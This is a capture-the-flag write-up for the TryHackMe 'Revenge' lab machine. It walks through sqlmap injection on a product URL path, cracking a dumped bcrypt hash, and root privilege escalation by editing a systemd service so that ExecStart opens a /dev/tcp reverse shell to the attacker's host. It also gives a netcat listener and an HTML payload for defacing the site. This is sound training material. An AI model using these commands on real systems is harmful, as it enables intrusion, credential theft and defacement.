# Try Hack Me - Revenge
# Author: Atharva Bordavekar
# Difficulty: Medium
# Points: 90
# Vulnerabilities: SQLi, Credential Theft, Hash cracking, systemd service file abuse

# Phase 1 - Reconnaissance:

port scan:

```bash
nmap -p- --min-rate=1000 <target_ip>
```
`PORT   STATE SERVICE`

`22/tcp open  ssh`

`80/tcp open  http`

so it is a classic web enumeration CTF. lets start fuzzing the web directories.

```bash
gobuster dir -u http://<target_ip> -w /usr/share/wordlists/dirb/common.txt 
```
`admin                (Status: 200) [Size: 4983]`

`contact              (Status: 200) [Size: 6906]`

`index                (Status: 200) [Size: 8541]`

`login                (Status: 200) [Size: 4980]`

`products             (Status: 200) [Size: 7254]`

`static               (Status: 301) [Size: 178] [--> http://10.49.175.150/static/]`


the /admin and /login pages were my initial attack vectors but after hours of manual and automated enumeration, i could not find any vulnerability. tried IDOR, SQLis, XSS aswell as failed SSRF attempts but nothing worked. 

gave a sqlmap a spin to check whether i could find any databases. i tried to inject the "action" parameter in the /admin and /login field but both were unsuccessul.

![failure](https://github.com/realatharva15/revenge_writeup/blob/main/images/IDORfail.png)

thats when i went back to the website to carry out some more manual enumeration.

at the /products directory, something unusual was found. 

![products](https://github.com/realatharva15/revenge_writeup/blob/main/images/breakthrough.png)

here the page was changing with a change in the sub-directories of /products and the pattern was predictable. this must be the actual attack vector.

`NOTE: The vulnerability is in the URL path segment (not a traditional ?key=value parameter).`

```bash
sqlmap -u http://<target_ip>/products/1 --dbs --batch
```
![databasebetter](https://github.com/realatharva15/revenge_writeup/blob/main/images/betterdatabasesqlmap.png)

this revealed an entire database of the website and an interesting table was revealed which is named "duckyinc".

```bash
sqlmap -u http://<target_ip>/products/1 --batch -D duckyinc --tables
```
![tables](https://github.com/realatharva15/revenge_writeup/blob/main/images/duckyinc.png)

this revealed all the tables present in the duckyinc database. lets now dump all the contents of these tables using the --dump flag instead of the --tables flag

```bash
sqlmap -u http://<target_ip>/products/1 --batch -D duckyinc --dump
```

# Phase 2 - Initial Foothold:

now we have the credentials of the users along with the system_users. the username is in plaintext while the passwords are hashed. lets use online as well as offline tools to identify the hash type. in the `users` table the flag1 is found. our primary target will be the `server-admin` . i used the online hash identifier and found the exact hash-type. 

![hashidentifier](https://github.com/realatharva15/revenge_writeup/blob/main/images/hashidentifier.png)

lets use hashcat to crack the hash.

```bash
# first save the hash in a file named admin.hash
hashcat -m 3200 -a 0 admin.hash /usr/share/wordlists/rockyou.txt
```
within a few minutes, the hash is cracked and we get the password.

![hashcat](https://github.com/realatharva15/revenge_writeup/blob/main/images/hashcat.png)

lets ssh into the machine with username as `server-admin`

```bash
ssh server-admin@<target_ip> 

# enter the password when prompted
```
we have access to the ssh of the machine now. the `flag2` is present in the home directory of the server-admin. lets find out whether `server-admin` has any sudo privileges or not.

```bash 
sudo -l
```
![sudoprivileges](https://github.com/realatharva15/revenge_writeup/blob/main/images/sudoprivileges.png)

i used AI to research about this type of privilege escalation and found out some key insights. 

# Phase 3 - Privilege Escalation:

using sudoedit we can make changes to the systemd service file. a systemd service file defines how a background service (daemon) should start, stop, restart, and behave on a Linux system. now since we have the root level edit access over this service file, we can abuse it in such a way that we can get a reverse shell as root on our attacker machine.

```bash
# open the service file 
sudoedit /etc/systemd/system/duckyinc.service
```

here as you can see changes are to be made only in the `User` and `ExecStart` placeholders. replace `flask-user` by `root` and replace the entire `ExecStart` value by `/bin/bash -c "bash -i >& /dev/tcp/<attacker_ip>/4444 0>&1"` . once this is done save the contents and close the editor. 

the final file should look something like this:

![systemd](https://github.com/realatharva15/revenge_writeup/blob/main/images/sudoedit.png)

```bash
#make systemd aware of the changes
sudo systemctl daemon-reload
```
now just reload the systemd configurations to make systemd aware of the modified service file. after that we just restart the systemd service file to trigger the reverseshell. but before triggering the reverse shell just make sure to setup a netcat listener at port 4444.

```bash
nc -lnvp 4444
```
now systemd will run the ExecStart command as root because User=root was specified 

```bash
# trigger the reverse shell
sudo systemctl restart duckyinc.service
```

and just like that we get a reverseshell as root. lets find the index.html file to deface it.

```bash
find / -name "index.html" 2>/dev/null
```
there are a lot of `index.html` files on the system but the relevant one is the one at `/var/www/duckyinc/templates/index.html`. lets quickly overwrite this file.

```bash
cat > /var/www/duckyinc/templates/index.html << 'EOF'
<!DOCTYPE html>
<html>
<head>
    <title>HACKED - Rubber Ducky Inc.</title>
    <style>
        body {
            background: #000;
            color: #0f0;
            text-align: center;
            font-family: monospace;
            padding-top: 20%;
            margin: 0;
        }
        h1 {
            font-size: 72px;
            text-shadow: 0 0 10px #0f0;
        }
        .flag {
            margin-top: 50px;
            font-size: 20px;
            color: #ff0;
        }
    </style>
</head>
<body>
    <h1>🔥 COMPROMISED 🔥</h1>
    <p>Rubber Ducky Inc. has been successfully breached.</p>
    <p>Billy sends his regards. Payment confirmed. 💰</p>
    <div class="flag">THM rocks</div>
</body>
</html>
EOF
```

![defaced](https://github.com/realatharva15/revenge_writeup/blob/main/images/defacedwebsite.png)

now lets check the `/root` directory to grab the flag3.txt. 

`NOTE: i guess we have to visit the website in the browser after defacing it to spawn the flag3.txt`

and just like that, we have the final flag of this CTF!

